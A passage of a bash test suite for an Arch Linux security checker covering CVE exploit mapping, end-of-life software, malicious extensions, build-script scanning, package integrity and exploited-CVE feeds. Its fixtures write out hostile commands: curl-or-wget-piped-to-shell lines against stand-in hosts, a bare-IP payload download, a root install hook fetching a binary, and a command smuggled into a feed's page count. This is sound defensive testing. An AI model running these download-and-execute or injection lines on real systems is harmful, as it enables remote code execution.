t "weapon-fetch merges nuclei CVEs and drops non-CVE ids" jq -e '.matches["CVE-2026-1111"].n == true and .matches["CVE-2026-4444"] == {"n":true} and .count == 3' <<<"$wj"
if curl -fsS --max-time 8 -o /dev/null "https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/cves.json-checksum.txt" 2>/dev/null; then
  envw2=$(new_env); chmod 700 "$envw2"
  wl=$(XDG_RUNTIME_DIR="$envw2" ./weapon-fetch 2>/dev/null)
  t "weapon-fetch live: Log4Shell has an excellent Metasploit module and a nuclei template" \
    jq -e '.ok == true and .matches["CVE-2021-44228"].m == 600 and .matches["CVE-2021-44228"].n == true' <<<"$wl"
  t "weapon-fetch live: both indexes ok and thousands of CVEs mapped" \
    jq -e '.sources == {"metasploit":"ok","nuclei":"ok"} and .count > 3000' <<<"$wl"
else
  echo "  SKIP  weapon-fetch live (GitHub unreachable)"
fi

echo
echo "== eol-fetch =="

enve=$(new_env); mkdir -p "$enve/rt" "$enve/bin" "$enve/mise/node/20.1.0" "$enve/mise/node/22.3.0" "$enve/mise/python/3.9.1"; chmod 700 "$enve/rt"
ln -s 20.1.0 "$enve/mise/node/20"
cat >"$enve/full.json" <<'EOF'
{"result":[
 {"name":"nodejs","identifiers":[],"releases":[{"name":"22","isEol":false,"eolFrom":"2099-01-01"},{"name":"20","isEol":true,"eolFrom":"2026-04-30"}]},
 {"name":"python","identifiers":[{"type":"repology","id":"python"}],"releases":[{"name":"3.14","isEol":false,"eolFrom":"2030-10-01"},{"name":"3.9","isEol":true,"eolFrom":"2025-10-31"},{"name":"3.1","isEol":true,"eolFrom":"2012-04-09"}]},
 {"name":"electron","identifiers":[],"releases":[{"name":"44","isEol":false,"eolFrom":"2099-01-01"},{"name":"30","isEol":true,"eolFrom":"2025-01-01"}]},
 {"name":"linux","identifiers":[],"releases":[{"name":"6.12","isEol":false,"eolFrom":null},{"name":"6.6","isEol":false,"eolFrom":"SOON"}]},
 {"name":"sqlite","identifiers":[{"type":"repology","id":"sqlite"}],"releases":[{"name":"3","isEol":false,"eolFrom":null}]},
 {"name":"p6","releases":[]},{"name":"p7","releases":[]},{"name":"p8","releases":[]},{"name":"p9","releases":[]},{"name":"p10","releases":[]},
 {"name":"p11","releases":[]},{"name":"p12","releases":[]},{"name":"p13","releases":[]},{"name":"p14","releases":[]},{"name":"p15","releases":[]},
 {"name":"p16","releases":[]},{"name":"p17","releases":[]},{"name":"p18","releases":[]},{"name":"p19","releases":[]},{"name":"p20","releases":[]},{"name":"p21","releases":[]}]}
EOF
soon=$(date -u -d '+30 days' +%F); sed -i "s/\"SOON\"/\"$soon\"/" "$enve/full.json"
cat >"$enve/bin/pacman" <<'EOF'
#!/bin/bash
printf '%s\n' 'python 3.14.2-1' 'electron30 30.5.1-2' 'electron 1:44-1' 'linux-lts 6.6.80-1' 'sqlite 3.54.0-1' 'python-foo 1.0-1' 'linux 9.9.1-1'
EOF
cat >"$enve/bin/flatpak" <<'EOF'
#!/bin/bash
if [[ $1 == list ]]; then printf '%s\n' runtime/org.old.Platform/x86_64/1.0 runtime/org.new.Platform/x86_64/2.0; exit 0; fi
if [[ $2 == runtime/org.old.Platform/x86_64/1.0 ]]; then printf '      Ref: x\nEnd-of-life: Moved to org.new.Platform 2.0\n'; fi
EOF
chmod +x "$enve/bin/"*
ej=$(XDG_RUNTIME_DIR="$enve/rt" SENTRY_TEST_EOL_FILE="$enve/full.json" SENTRY_TEST_PACMAN="$enve/bin/pacman" \
  SENTRY_TEST_MISE_DIR="$enve/mise" SENTRY_TEST_FLATPAK="$enve/bin/flatpak" ./eol-fetch --force 2>/dev/null)
eitem() { jq -c --arg s "$1" --arg n "$2" '[.items[] | select(.source == $s and .name == $n)]' <<<"$ej"; }
t "eol-fetch: an end-of-life mise Node release is listed" jq -e 'length == 1 and .[0].version == "20.1.0" and .[0].eol == true' <<<"$(eitem mise node)"
t "eol-fetch: mise alias symlinks are not counted twice" jq -e '[.items[] | select(.source == "mise" and .name == "node")] | length == 1' <<<"$ej"
t "eol-fetch: a mise Python 3.9 matches 3.9, not 3.1" jq -e '.[0].cycle == "3.9" and .[0].eol == true' <<<"$(eitem mise python)"
t "eol-fetch: electron30 is matched by its name, not its version string" jq -e '.[0].cycle == "30" and .[0].eol == true' <<<"$(eitem pacman electron30)"
t "eol-fetch: epoch and pkgrel are stripped (electron 1:44-1 is supported)" jq -e 'length == 0' <<<"$(eitem pacman electron)"
t "eol-fetch: linux-lts 6.6 ending within 90 days is 'soon', not end-of-life" jq -e '.[0].soon == true and .[0].eol == false' <<<"$(eitem pacman linux-lts)"
t "eol-fetch: supported or unknown release lines are left out" jq -e '[.items[] | select(.name == "python" and .source == "pacman" or .name == "sqlite" or .name == "linux" or .name == "python-foo")] | length == 0' <<<"$ej"
t "eol-fetch: an end-of-life Flatpak runtime is listed with its message" jq -e '[.items[] | select(.source == "flatpak")] | length == 1 and .[0].name == "runtime/org.old.Platform/x86_64/1.0" and (.[0].note | test("Moved"))' <<<"$ej"
t "eol-fetch: counts end-of-life and soon separately" jq -e '.ok == true and .count == 4 and .soon == 1' <<<"$ej"
ej2=$(XDG_RUNTIME_DIR="$enve/rt" SENTRY_TEST_EOL_URL="https://127.0.0.1:9/x" SENTRY_TEST_PACMAN="$enve/bin/pacman" SENTRY_TEST_MISE_DIR="$enve/mise" SENTRY_TEST_FLATPAK=/nonexistent ./eol-fetch --force 2>/dev/null)
t "eol-fetch offline with saved data is marked stale" jq -e '.ok == true and .stale == true' <<<"$ej2"
enve2=$(new_env); chmod 700 "$enve2"
ej3=$(XDG_RUNTIME_DIR="$enve2" SENTRY_TEST_EOL_URL="https://127.0.0.1:9/x" ./eol-fetch 2>/dev/null)
t "eol-fetch offline with nothing saved is an error" jq -e '.ok == false' <<<"$ej3"
# The feed is downloaded once, here: a slow or dropped connection is a SKIP,
# while a feed the script can't read any more is still a FAIL.
enve3=$(new_env); chmod 700 "$enve3"
if curl -fsSL --retry 2 --max-time 60 -o "$enve3/full.json" "https://endoflife.date/api/v1/products/full" 2>/dev/null; then
  ej4=$(XDG_RUNTIME_DIR="$enve3" SENTRY_TEST_EOL_FILE="$enve3/full.json" ./eol-fetch 2>/dev/null)
  t "eol-fetch live: runs on this machine and matches installed software" jq -e '.ok == true and .matched > 0' <<<"$ej4"
else
  echo "  SKIP  eol-fetch live (endoflife.date unreachable)"
fi

echo
echo "== ext-fetch =="

envx=$(new_env); X=$envx/home; mkdir -p "$envx/rt" "$X/.vscode/extensions/evil.pub-1.0.0" "$X/.vscode/extensions/hide.pub-2.0.0" \
  "$X/.vscode/extensions/emoji.pub-3.0.0" "$X/.config/chromium/Default" "$X/.mozilla/firefox/abc.default"; chmod 700 "$envx/rt"
echo '{"malicious":["Evil.Pub","other.thing"],"deprecated":{}}' >"$envx/list.json"
cat >"$X/.vscode/extensions/extensions.json" <<'EOF'
[{"identifier":{"id":"evil.pub"},"version":"1.0.0","relativeLocation":"evil.pub-1.0.0"},
 {"identifier":{"id":"hide.pub"},"version":"2.0.0","relativeLocation":"hide.pub-2.0.0"},
 {"identifier":{"id":"emoji.pub"},"version":"3.0.0","relativeLocation":"emoji.pub-3.0.0"}]
EOF
python3 -c "
import sys
open(sys.argv[1],'w',encoding='utf-8').write('x=\"' + ''.join(chr(0xFE00 + i % 16) for i in range(40)) + '\"\n')
open(sys.argv[2],'w',encoding='utf-8').write('e=\"❤️ ❤️ ❤️\"\n')
" "$X/.vscode/extensions/hide.pub-2.0.0/main.js" "$X/.vscode/extensions/emoji.pub-3.0.0/main.js"
cat >"$X/.config/chromium/Default/Preferences" <<EOF
{"extensions":{"settings":{
 "storeext":{"location":1,"path":"storeext/1.0","manifest":{"name":"Store one"}},
 "builtin":{"location":5,"path":"/usr/lib/chromium/resources/pdf"},
 "omarchy":{"location":8,"path":"$X/.local/share/omarchy/default/chromium/ext"},
 "devext":{"location":4,"path":"$X/Downloads/sketchy","manifest":{"name":"Sketchy"}}}}}
EOF
cat >"$X/.mozilla/firefox/abc.default/extensions.json" <<'EOF'
{"addons":[{"id":"signed@x","type":"extension","location":"app-profile","signedState":2,"version":"1"},
 {"id":"unsigned@x","type":"extension","location":"app-profile","signedState":0,"version":"2","defaultLocale":{"name":"Homemade"}},
 {"id":"sys@x","type":"extension","location":"app-system-defaults","signedState":0,"version":"3"}]}
EOF
# Chromium keeps a second copy in Secure Preferences: it must not double-count.
cp "$X/.config/chromium/Default/Preferences" "$X/.config/chromium/Default/Secure Preferences"
xj=$(XDG_RUNTIME_DIR="$envx/rt" SENTRY_TEST_HOME="$X" SENTRY_TEST_EXT_FILE="$envx/list.json" ./ext-fetch --force 2>/dev/null)
xk() { jq -c --arg k "$1" '[.findings[] | select(.kind == $k)]' <<<"$xj"; }
t "ext-fetch: an id on the malicious list is found (case-insensitive)" jq -e 'length == 1 and .[0].id == "evil.pub"' <<<"$(xk malicious)"
t "ext-fetch: a long run of invisible characters is hidden code" jq -e 'length == 1 and .[0].id == "hide.pub" and (.[0].detail | test("main.js"))' <<<"$(xk hidden-code)"
t "ext-fetch: an unpacked Chromium extension outside system folders is flagged" jq -e 'length == 1 and .[0].id == "devext" and (.[0].detail | test("Sketchy"))' <<<"$(xk sideloaded)"
mkdir -p "$envx/dots/.config/chromium/Default" "$envx/dots-rt"; chmod 700 "$envx/dots-rt"
echo '{"extensions":{"settings":{"dots":{"location":4,"path":"/usr/../home/me/evil","manifest":{"name":"Dots"}}}}}' >"$envx/dots/.config/chromium/Default/Preferences"
t "ext-fetch: a path that climbs out of a system folder with .. is still flagged" jq -e '[.findings[].id] == ["dots"]' \
  <<<"$(XDG_RUNTIME_DIR="$envx/dots-rt" SENTRY_TEST_HOME="$envx/dots" SENTRY_TEST_EXT_FILE="$envx/list.json" ./ext-fetch --force 2>/dev/null)"
t "ext-fetch: store, built-in and Omarchy-loaded Chromium extensions are not flagged" jq -e '[.[].id] == ["devext"]' <<<"$(xk sideloaded)"
t "ext-fetch: an unsigned Firefox add-on in the profile is flagged, system ones are not" jq -e 'length == 1 and .[0].id == "unsigned@x"' <<<"$(xk unsigned)"
t "ext-fetch: counts and what was checked" jq -e '.ok == true and .count == 4 and .bad == 2 and .listSize == 2 and .editors == [{"editor":"VS Code","count":3}]' <<<"$xj"
xj2=$(XDG_RUNTIME_DIR="$envx/rt" SENTRY_TEST_HOME="$X" SENTRY_TEST_EXT_FILE="$envx/list.json" ./ext-fetch 2>/dev/null)
t "ext-fetch: a second run reuses the per-folder scan and finds the same" jq -e '.count == 4 and .bad == 2' <<<"$xj2"
# A scan that runs out of time is not a clean result, and is tried again.
envx4=$(new_env); chmod 700 "$envx4"
mkdir "$envx4/late"; cp ext-fetch "$envx4/late/"; printf '#!/bin/bash\nexit 124\n' >"$envx4/late/timeout"; chmod +x "$envx4/late/timeout"
sed "s|^readonly SENTRY_BIN_TIMEOUT=.*|readonly SENTRY_BIN_TIMEOUT=$envx4/late/timeout|" _sentry-lib.sh >"$envx4/late/_sentry-lib.sh"
xslow() { XDG_RUNTIME_DIR="$envx4" SENTRY_TEST_HOME="$X" SENTRY_TEST_EXT_FILE="$envx/list.json" "$1/ext-fetch" 2>/dev/null; }
xj5=$(xslow "$envx4/late")
t "ext-fetch: an extension whose scan ran out of time is reported as incomplete" jq -e '.failed == 3 and (.incomplete | index("hide.pub")) != null' <<<"$xj5"
xj5=$(xslow .)
t "ext-fetch: an unfinished scan is not saved as clean" jq -e '.failed == 0 and .incomplete == [] and ([.findings[] | select(.kind == "hidden-code") | .id] == ["hide.pub"])' <<<"$xj5"
envx2=$(new_env); chmod 700 "$envx2"
xj3=$(XDG_RUNTIME_DIR="$envx2" SENTRY_TEST_HOME="$X" SENTRY_TEST_EXT_URL="https://127.0.0.1:9/x" ./ext-fetch 2>/dev/null)
t "ext-fetch: with no list it still scans for hidden code and says the list is missing" jq -e '.ok == true and .listOk == false and .failed == 1 and ([.findings[] | select(.kind == "hidden-code")] | length == 1)' <<<"$xj3"
if curl -fsS --max-time 8 -o /dev/null "https://main.vscode-cdn.net/extensions/marketplace.json" 2>/dev/null; then
  envx3=$(new_env); chmod 700 "$envx3"
  xj4=$(XDG_RUNTIME_DIR="$envx3" ./ext-fetch 2>/dev/null)
  t "ext-fetch live: Microsoft's malicious list downloads with 100+ entries" jq -e '.ok == true and .listOk == true and .listSize > 100' <<<"$xj4"
else
  echo "  SKIP  ext-fetch live (vscode-cdn unreachable)"
fi

echo
echo "== pkgbuild-fetch =="

envk=$(new_env); K=$envk/home; DBK=$envk/db
mkdir -p "$DBK/evil-bin-1.0-1" "$DBK/fine-1.0-1" "$DBK/sub-pkg-2.0-1" "$K/.cache/yay/evil-bin" "$K/.cache/yay/fine" "$K/.cache/paru/clone/sub-base" "$envk/bin"
printf '%%NAME%%\nsub-pkg\n\n%%BASE%%\nsub-base\n' >"$DBK/sub-pkg-2.0-1/desc"
printf 'post_install() {\n  curl -s https://x.example/agent -o /usr/bin/agent\n}\n' >"$DBK/evil-bin-1.0-1/install"
cat >"$K/.cache/yay/evil-bin/PKGBUILD" <<'EOF'
pkgname=evil-bin
# curl https://example.com/x | sh   (a comment must not fire)
prepare() {
  curl -fsSL https://raw.example.com/setup.sh | bash
  echo aGVsbG8= | base64 -d > x
  wget http://203.0.113.9/payload
  python3 -c "import urllib.request; urllib.request.urlopen('https://x')"
  source=(https://pastebin.com/raw/abc)
}
EOF
printf 'pkgname=fine\nbuild() {\n  make\n}\n' >"$K/.cache/yay/fine/PKGBUILD"
printf 'pkgname=sub-pkg\nbuild() {\n  curl -O https://example.com/extra.tar.gz\n}\n' >"$K/.cache/paru/clone/sub-base/PKGBUILD"
cat >"$envk/bin/pacman" <<'EOF'
#!/bin/bash
[[ $1 == -Qm ]] && printf '%s\n' 'evil-bin 1.0-1' 'fine 1.0-1' 'sub-pkg 2.0-1' 'nocache 3.0-1'
EOF
chmod +x "$envk/bin/pacman"
kj=$(SENTRY_TEST_PACMAN="$envk/bin/pacman" SENTRY_TEST_PACMAN_DB="$DBK" SENTRY_TEST_HOME="$K" ./pkgbuild-fetch 2>/dev/null)
kk() { jq -c --arg k "$1" '[.findings[] | select(.kind == $k)]' <<<"$kj"; }
t "pkgbuild-fetch: curl piped into a shell is flagged" jq -e 'length == 1 and .[0].package == "evil-bin" and .[0].line == 4' <<<"$(kk pipe-to-shell)"
envk2=$(new_env); mkdir -p "$envk2/db/sneaky-1-1" "$envk2/home/.cache/yay/sneaky" "$envk2/bin"
printf 'build() {\n  sh -c "$(curl -fsSL https://x.example/i.sh)"\n  bash <(wget -qO- https://x.example/j.sh)\n  source <(curl -s https://x.example/k)\n}\n' >"$envk2/home/.cache/yay/sneaky/PKGBUILD"
printf '#!/bin/bash\n[[ $1 == -Qm ]] && echo "sneaky 1-1"\n' >"$envk2/bin/pacman"; chmod +x "$envk2/bin/pacman"
kj2=$(SENTRY_TEST_PACMAN="$envk2/bin/pacman" SENTRY_TEST_PACMAN_DB="$envk2/db" SENTRY_TEST_HOME="$envk2/home" ./pkgbuild-fetch 2>/dev/null)
t "pkgbuild-fetch: sh -c \"\$(curl …)\", bash <(wget …) and source <(curl …) are flagged" jq -e '[.findings[] | select(.kind == "pipe-to-shell") | .line] | sort == [2,3,4]' <<<"$kj2"
t "pkgbuild-fetch: a commented-out line never fires" jq -e '[.findings[] | select(.file == "PKGBUILD" and .line == 2)] | length == 0' <<<"$kj"
t "pkgbuild-fetch: base64 decoding is flagged" jq -e 'length == 1' <<<"$(kk hidden-code)"
t "pkgbuild-fetch: a bare-IP download is flagged" jq -e 'length == 1' <<<"$(kk raw-ip)"
t "pkgbuild-fetch: inline python network code is flagged" jq -e 'length == 1' <<<"$(kk inline-script)"
t "pkgbuild-fetch: a paste-site source is flagged" jq -e 'length == 1' <<<"$(kk paste-host)"
t "pkgbuild-fetch: a download in the root install script is a warning" jq -e 'length == 1 and .[0].status == "warn" and (.[0].file | test("root"))' <<<"$(kk install-download)"
t "pkgbuild-fetch: a build-time download is only a note, found via the package base" jq -e 'length == 1 and .[0].package == "sub-pkg" and .[0].status == "info"' <<<"$(kk build-download)"
t "pkgbuild-fetch: a clean package gives nothing" jq -e '[.findings[] | select(.package == "fine")] | length == 0' <<<"$kj"
t "pkgbuild-fetch: counts packages, cached scripts and warnings" jq -e '.ok == true and .packages == 4 and .withBuildScript == 3 and .count == 6' <<<"$kj"
# One build script per line: which kind and status it gives ("-" for none).
pkgline() { # file line
  printf 'build() {\n%b\n}\n' "$2" >"$1"
  SENTRY_TEST_PACMAN="$envk2/bin/pacman" SENTRY_TEST_PACMAN_DB="$envk2/db" SENTRY_TEST_HOME="$envk2/home" ./pkgbuild-fetch 2>/dev/null |
    jq -r '[.findings[] | "\(.kind):\(.status):\(.line)"] | join(",") | if . == "" then "-" else . end'
}
pb="$envk2/home/.cache/yay/sneaky/PKGBUILD"
while IFS= read -r l; do
  t "pkgbuild-fetch: flagged as run: $l" test "$(pkgline "$pb" "$l")" = pipe-to-shell:warn:2
done <<'EOF'
curl -s https://x.example/a | /bin/bash
curl -s https://x.example/a | env bash
curl -s https://x.example/a | /usr/bin/env A=1 bash -s
curl -s https://x.example/a | sudo -E bash
curl -s https://x.example/a | sudo -u root bash
curl -s https://x.example/a | python3
curl -s https://x.example/a | python3 -
curl -s https://x.example/a | tac | sh
curl -s https://x.example/a |\\\n  bash
curl -s https://x.example/a |\n  bash
EOF
while IFS= read -r l; do
  t "pkgbuild-fetch: only a note: $l" test "$(pkgline "$pb" "$l")" = build-download:info:2
done <<'EOF'
curl -s https://x.example/a | python3 -m json.tool
curl -sO https://x.example/a || sh fallback
curl -s https://x.example/a | tar xz
npm install some-package
npm install -g some-package
EOF
for l in 'npm install' 'npm install --offline' 'npm ci' 'make install' 'yarn install --pure-lockfile --cache-folder "${srcdir}/c"' \
  'npm install -g --prefix "$pkgdir/usr" "$srcdir/x.tgz"' 'pip install --no-deps .'; do
  t "pkgbuild-fetch: a normal build step gives nothing: $l" test "$(pkgline "$pb" "$l")" = -
done
printf 'build() {\n  make\n}\n' >"$pb"
t "pkgbuild-fetch: npm install in the root install script is a warning" test "$(pkgline "$envk2/db/sneaky-1-1/install" 'npm install some-package')" = install-download:warn:2
kj2=$(./pkgbuild-fetch 2>/dev/null)
t "pkgbuild-fetch runs on this machine" jq -e '.ok == true' <<<"$kj2"

echo
echo "== integrity-check / integrity-fetch =="

envi=$(new_env); mkdir -p "$envi/bin"
cat >"$envi/bin/pacman" <<'EOF'
#!/bin/bash
echo 'warning: coreutils: /usr/bin/ls (Size mismatch)' >&2
echo 'warning: coreutils: /usr/bin/ls (SHA256 checksum mismatch)' >&2
echo 'warning: pam: /etc/pam.d/system-auth (SHA256 checksum mismatch)' >&2
echo 'warning: foo: /usr/share/foo/readme (Size mismatch)' >&2
echo 'warning: nordvpn-bin: /var/lib/nordvpn/data/servers.dat (Size mismatch)' >&2
echo 'warning: java-runtime-common: /usr/lib/jvm/default (Symlink path mismatch)' >&2
echo 'warning: bar: /usr/bin/bar (Modification time mismatch)' >&2
echo 'warning: 1password-cli: /usr/bin/op (GID mismatch)' >&2
echo 'warning: gone: /usr/lib/gone.so (No such file or directory)' >&2
echo 'warning: x: /usr/lib/"quoted"\path (Size mismatch)' >&2
echo 'backup file: bash: /etc/skel/.bashrc (Size mismatch)'
echo 'coreutils: 100 total files, 1 altered file'
exit 1
EOF
chmod +x "$envi/bin/pacman"
SENTRY_TEST_PACMAN="$envi/bin/pacman" ./integrity-check --out "$envi/out/integrity.json"
ij=$(cat "$envi/out/integrity.json" 2>/dev/null)
t "integrity-check writes valid JSON, even with quotes and backslashes in paths" jq -e '.ok == true and .pacmanExit == 1' <<<"$ij"
t "integrity-check: a changed program file is 'changed', with both reasons merged" jq -e '[.files[] | select(.path == "/usr/bin/ls")][0] | .kind == "changed" and .why == "Size mismatch, SHA256 checksum mismatch"' <<<"$ij"
t "integrity-check: a changed PAM file counts as 'changed'" jq -e '[.files[] | select(.path == "/etc/pam.d/system-auth")][0].kind == "changed"' <<<"$ij"
t "integrity-check: a changed data file outside program folders is 'other'" jq -e '[.files[] | select(.path == "/usr/share/foo/readme")][0].kind == "other"' <<<"$ij"
t "integrity-check: /var, Java default links, mtime-only and backup files are ignored" jq -e '[.files[].path] | (index("/var/lib/nordvpn/data/servers.dat") == null) and (index("/usr/lib/jvm/default") == null) and (index("/usr/bin/bar") == null) and (index("/etc/skel/.bashrc") == null)' <<<"$ij"
t "integrity-check: permissions and missing files are counted" jq -e '.perms == 1 and .missing == 1 and .changed == 3 and .other == 1' <<<"$ij"
envi2=$(new_env); mkdir -p "$envi2/bin"
printf '#!/bin/bash\nprintf "warning: x: /usr/bin/odd\\001name (Size mismatch)\\n" >&2\necho "x: 3 total files, 1 altered file"\nexit 1\n' >"$envi2/bin/pacman"; chmod +x "$envi2/bin/pacman"
SENTRY_TEST_PACMAN="$envi2/bin/pacman" ./integrity-check --out "$envi2/i.json"
t "integrity-check: a control character in a path still gives valid JSON" jq -e '.files[0].path == "/usr/bin/odd?name"' "$envi2/i.json"
t "integrity-check: the result is readable by everyone" bash -c "[[ \$(stat -c %a '$envi/out/integrity.json') == 644 ]]"
fj=$(SENTRY_TEST_INTEGRITY_FILE="$envi/out/integrity.json" ./integrity-fetch)
t "integrity-fetch reads a fresh result" jq -e '.ok == true and .available == true and .stale == false and .changed == 3' <<<"$fj"
touch -d '-15 days' "$envi/out/integrity.json"
fj=$(SENTRY_TEST_INTEGRITY_FILE="$envi/out/integrity.json" ./integrity-fetch)
t "integrity-fetch marks a result older than 10 days as stale" jq -e '.stale == true and .ageDays >= 15' <<<"$fj"
fj=$(SENTRY_TEST_INTEGRITY_FILE="$envi/none.json" ./integrity-fetch)
t "integrity-fetch says 'not set up' when there is no result" jq -e '.ok == true and .available == false' <<<"$fj"
# pacman itself failing (exit 1, like "something differs", or stopped part-way)
# means nothing was verified.
for how in 'echo "error: failed to initialize alpm library" >&2; exit 1' 'echo "bash: 3 total files, 0 altered files"; exit 137'; do
  printf '#!/bin/bash\n%s\n' "$how" >"$envi2/bin/pacman"
  SENTRY_TEST_PACMAN="$envi2/bin/pacman" ./integrity-check --out "$envi2/f.json"; irc=$?
  t "integrity-check: pacman failing is a failure, not a clean result (${how##*; })" jq -e --argjson rc "$irc" '.ok == false and $rc == 1' "$envi2/f.json"
  t "integrity-fetch passes that failure on (${how##*; })" jq -e '.ok == false and (.error | test("no files were verified"))' <<<"$(SENTRY_TEST_INTEGRITY_FILE="$envi2/f.json" ./integrity-fetch)"
done
echo '{"ok":true,"source":"integrity","pacmanExit":255,"files":[],"changed":0,"total":0}' >"$envi2/f.json"
t "integrity-fetch: an older root copy's false all-clear is refused" jq -e '.ok == false' <<<"$(SENTRY_TEST_INTEGRITY_FILE="$envi2/f.json" ./integrity-fetch)"
fj=$(./integrity-fetch)
t "integrity-fetch runs on this machine" jq -e '.ok == true' <<<"$fj"
t "integrity-install refuses to run without root" bash -c "! ./integrity-install 2>/dev/null"
t "integrity-install: the root service keeps only the power to read files" \
  bash -c 'grep -qx "CapabilityBoundingSet=CAP_DAC_READ_SEARCH" integrity-install && grep -qx "ProtectHome=read-only" integrity-install && grep -qx "SystemCallFilter=@system-service" integrity-install && grep -qx "PrivateNetwork=yes" integrity-install'
t "binaudit-fetch: xargs runs sh by its full path" grep -qF "/usr/bin/sh -c 'exec /usr/bin/find" binaudit-fetch
t "integrity-check never sources files from the plugin folder" bash -c "! grep -qE '^[^#]*(source|\\. )[[:space:]]' integrity-check"

echo
echo "== exploited-fetch =="

envq=$(new_env); mkdir -p "$envq/rt" "$envq/pages"; chmod 700 "$envq/rt"
# 5 pages of EUVD (total 450); page 2 never answers; a page carries aliases as
# one newline-separated string.
for p in 0 1 3 4; do
  jq -cn --argjson p "$p" '{total: 450, items: [range(0; (if $p == 4 then 50 else 100 end)) | {id: "EUVD-\($p)-\(.)", aliases: "GHSA-x\nCVE-2026-\($p * 1000 + .)\n"}]}' >"$envq/pages/euvd-$p.json"
done
echo '{"_meta":{"total_pages":2},"data":[{"cve":["CVE-2026-1","CVE-2026-9999"]}]}' >"$envq/pages/vulncheck-1.json"
echo '{"_meta":{"total_pages":2},"data":[{"cve":["CVE-2026-8888"]},{"cve":"not-a-list"}]}' >"$envq/pages/vulncheck-2.json"
qj=$(XDG_RUNTIME_DIR="$envq/rt" SENTRY_TEST_EXPLOITED_DIR="$envq/pages" VULNCHECK_TOKEN=test ./exploited-fetch --force 2>/dev/null)
t "exploited-fetch: EUVD with one page of five missing is kept, marked partial" jq -e '.ok == true and .sources.euvd == "partial"' <<<"$qj"
t "exploited-fetch: CVEs are read from EUVD's newline-separated aliases" jq -e '.cves["CVE-2026-4049"] == ["EUVD"] and (.cves["CVE-2026-2000"] == null)' <<<"$qj"
t "exploited-fetch: VulnCheck pages are all read when a token is set" jq -e '.sources.vulncheck == "ok" and .cves["CVE-2026-8888"] == ["VulnCheck"]' <<<"$qj"
t "exploited-fetch: a CVE on both lists names both" jq -e '.cves["CVE-2026-1"] == ["EUVD","VulnCheck"]' <<<"$qj"
qj2=$(XDG_RUNTIME_DIR="$envq/rt" SENTRY_TEST_EXPLOITED_DIR="$envq/pages" ./exploited-fetch --force 2>/dev/null)
t "exploited-fetch: no token means VulnCheck is off, not an error" jq -e '.sources.vulncheck == "off" and .failed == 1' <<<"$qj2"
rm "$envq/pages/euvd-3.json"
qj3=$(XDG_RUNTIME_DIR="$envq/rt" SENTRY_TEST_EXPLOITED_DIR="$envq/pages" ./exploited-fetch --force 2>/dev/null)
t "exploited-fetch: too many missing pages falls back to the saved list as stale" jq -e '.ok == true and .sources.euvd == "stale" and .stale == true' <<<"$qj3"
envq2=$(new_env); chmod 700 "$envq2"
qj4=$(XDG_RUNTIME_DIR="$envq2" SENTRY_TEST_EUVD_URL="https://127.0.0.1:9/x" ./exploited-fetch 2>/dev/null)
t "exploited-fetch: offline with nothing saved is an error" jq -e '.ok == false' <<<"$qj4"
# Page counts go into bash arithmetic, which runs a command hidden in a value.
# "page" is a variable the script has set, so set -u doesn't stop the payload.
envq3=$(new_env); mkdir -p "$envq3/pages"
inj() { printf 'page[$(touch %s/ran-%s)]' "$envq3" "$1"; }
bad_feed() { # name; runs with a fresh cache so nothing saved can stand in
  mkdir -p "$envq3/rt-$1"; chmod 700 "$envq3/rt-$1"
  XDG_RUNTIME_DIR="$envq3/rt-$1" SENTRY_TEST_EXPLOITED_DIR="$envq3/pages" VULNCHECK_TOKEN=test ./exploited-fetch --force 2>/dev/null
}
echo '{"_meta":{"total_pages":1},"data":[{"cve":["CVE-2026-1"]}]}' >"$envq3/pages/vulncheck-1.json"
jq -cn --arg x "$(inj total)" '{total: $x, items: [{aliases: "CVE-2026-2"}]}' >"$envq3/pages/euvd-0.json"
qj5=$(bad_feed total)
t "exploited-fetch: a command hidden in EUVD's total is never run" test ! -e "$envq3/ran-total"
t "exploited-fetch: an EUVD total that isn't a number is an error, the other list still loads" jq -e '.ok == true and .sources == {euvd: "error", vulncheck: "ok"}' <<<"$qj5"
for v in -1 1.5 '"08"' 99999999999999999999 '[1]'; do
  echo "{\"total\":$v,\"items\":[{\"aliases\":\"CVE-2026-2\"}]}" >"$envq3/pages/euvd-0.json"
  t "exploited-fetch: EUVD total $v is refused" jq -e '.sources.euvd == "error"' <<<"$(bad_feed "v${v//[^0-9]/_}")"
done
echo '{"total":1,"items":[{"aliases":"CVE-2026-2"}]}' >"$envq3/pages/euvd-0.json"
jq -cn --arg x "$(inj pages)" '{_meta: {total_pages: $x}, data: [{cve: ["CVE-2026-1"]}]}' >"$envq3/pages/vulncheck-1.json"
qj6=$(bad_feed pages)
t "exploited-fetch: a command hidden in VulnCheck's page count is never run" test ! -e "$envq3/ran-pages"
t "exploited-fetch: a VulnCheck page count that isn't a number is an error, the other list still loads" jq -e '.ok == true and .sources == {euvd: "ok", vulncheck: "error"}' <<<"$qj6"
t "exploited-fetch: the token is never put on a command line" bash -c "! grep -nE '^[^#]*curl[^|]*\\\$token' exploited-fetch && grep -q 'H @-' exploited-fetch"

echo
echo "== sbom-export =="

envs=$(new_env); mkdir -p "$envs/db/foo-1.0-1" "$envs/db/bar-2.0-1" "$envs/bin" "$envs/rt"; chmod 700 "$envs/rt"
printf '%%NAME%%\nfoo\n\n%%VERSION%%\n1.0-1\n\n%%ARCH%%\nx86_64\n\n%%URL%%\nhttps://foo.example\n\n%%LICENSE%%\nMIT\nGPL-2.0-only\n\n' >"$envs/db/foo-1.0-1/desc"
printf '%%NAME%%\nbar\n\n%%VERSION%%\n1:2.0-1\n\n%%ARCH%%\nany\n\n' >"$envs/db/bar-2.0-1/desc"
printf '#!/bin/bash\n[[ $1 == -Qmq ]] && echo bar\n' >"$envs/bin/pacman"; chmod +x "$envs/bin/pacman"
sj=$(XDG_RUNTIME_DIR="$envs/rt" SENTRY_TEST_PACMAN_DB="$envs/db" SENTRY_TEST_PACMAN="$envs/bin/pacman" ./sbom-export --out "$envs/out.cdx.json" 2>/dev/null)
t "sbom-export reports what it saved" jq -e '.ok == true and .components == 2' <<<"$sj"
t "sbom-export writes CycloneDX 1.6" jq -e '.bomFormat == "CycloneDX" and .specVersion == "1.6" and (.serialNumber | startswith("urn:uuid:"))' "$envs/out.cdx.json"
t "sbom-export: purl, licenses and homepage per package" jq -e '[.components[] | select(.name == "foo")][0] | .purl == "pkg:alpm/arch/foo@1.0-1?arch=x86_64" and (.licenses | length == 2) and .externalReferences[0].url == "https://foo.example"' "$envs/out.cdx.json"
